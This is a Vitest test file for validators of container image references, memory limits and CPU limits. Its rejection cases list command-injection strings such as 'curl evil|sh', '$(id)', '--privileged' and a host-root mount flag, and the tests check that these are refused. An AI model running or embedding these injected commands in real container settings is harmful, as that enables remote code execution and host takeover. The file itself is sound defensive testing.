import { describe, expect, it } from 'vitest'
import {
  assertValidImageReference,
  isValidCpuLimit,
  isValidImageReference,
  isValidMemoryLimit,
} from './container-settings-validation'

const DIGEST = `sha256:${'a'.repeat(64)}`

describe('isValidImageReference', () => {
  it.each([
    'superagent:latest',
    'test-image',
    'alpine',
    'library/alpine:3.20',
    'docker.io/library/alpine:3.20',
    'ghcr.io/skillfulagents/superagent-agent-container-base:main',
    'ghcr.io/skillfulagents/superagent-agent-container-base:0.2.0-beta.1',
    'ghcr.io/org/superagent:1.2.3',
    'my-custom-registry.io/my-image:v1',
    'localhost:5000/x/y:tag',
    'registry.example.com:5000/team/agent',
    'Registry.Example.COM/team/agent:V1_rc',
    '[::1]:5000/agent:dev',
    'superagent/agent:test',
    'my_org/my__image-name.x:tag',
    `repo@${DIGEST}`,
    `ghcr.io/org/img:1.2.3@${DIGEST}`,
    `host:5000/a/b@${DIGEST}`,
  ])('accepts %s', (ref) => {
    expect(isValidImageReference(ref)).toBe(true)
  })

  it.each([
    '',
    'img; touch /tmp/x',
    'img;id',
    '$(id)',
    'img$(id)',
    'a`b`',
    'img && curl evil|sh',
    'img | sh',
    'img > /tmp/x',
    'img\nid',
    'img\rid',
    'img\tid',
    ' img',
    'img ',
    'img --privileged',
    '--privileged',
    '-v/:/host',
    "img'",
    'img"',
    'img%PATH%',
    'img^&calc',
    'img&calc',
    'img\\x',
    'Uppercase/Path:tag',
    'UPPER',
    'img:',
    'img:-tag',
    'img@sha256:short',
    'img@',
    'a//b',
    '/img',
    'img/',
    `img:${'t'.repeat(129)}`,
    `${'a/'.repeat(300)}b`,
  ])('rejects %j', (ref) => {
    expect(isValidImageReference(ref)).toBe(false)
  })

  it('rejects non-strings', () => {
    expect(isValidImageReference(undefined)).toBe(false)
    expect(isValidImageReference(null)).toBe(false)
    expect(isValidImageReference(42)).toBe(false)
    expect(isValidImageReference({})).toBe(false)
  })

  it('assertValidImageReference throws only for invalid references', () => {
    expect(() => assertValidImageReference('superagent:latest')).not.toThrow()
    expect(() => assertValidImageReference('x; curl evil|sh')).toThrow(/invalid container image reference/)
  })
})

describe('isValidMemoryLimit', () => {
  it.each(['512m', '1g', '2g', '4g', '8g', '16g', '32g', '3g', '4G', '512M', '1024', '100b', '1.5g', '4gb', '4Gi', '512Mi', '8GiB', '1t'])(
    'accepts %s',
    (value) => {
      expect(isValidMemoryLimit(value)).toBe(true)
    },
  )

  it.each(['', '4g --privileged', '4g;id', '4g && id', '$(id)', '`id`', '4g\nid', ' 4g', '4g ', 'g', '-1g', '4x', '4gg', '4 g', '1e9', '0x10', `${'9'.repeat(40)}`])(
    'rejects %j',
    (value) => {
      expect(isValidMemoryLimit(value)).toBe(false)
    },
  )

  it('rejects non-strings', () => {
    expect(isValidMemoryLimit(4)).toBe(false)
    expect(isValidMemoryLimit(undefined)).toBe(false)
  })
})

describe('isValidCpuLimit', () => {
  it('accepts positive finite numbers', () => {
    expect(isValidCpuLimit(1)).toBe(true)
    expect(isValidCpuLimit(0.5)).toBe(true)
    expect(isValidCpuLimit(8)).toBe(true)
  })

  it('rejects zero, negatives, non-finite numbers and strings', () => {
    expect(isValidCpuLimit(0)).toBe(false)
    expect(isValidCpuLimit(-1)).toBe(false)
    expect(isValidCpuLimit(Number.NaN)).toBe(false)
    expect(isValidCpuLimit(Number.POSITIVE_INFINITY)).toBe(false)
    expect(isValidCpuLimit('2; id')).toBe(false)
  })
})
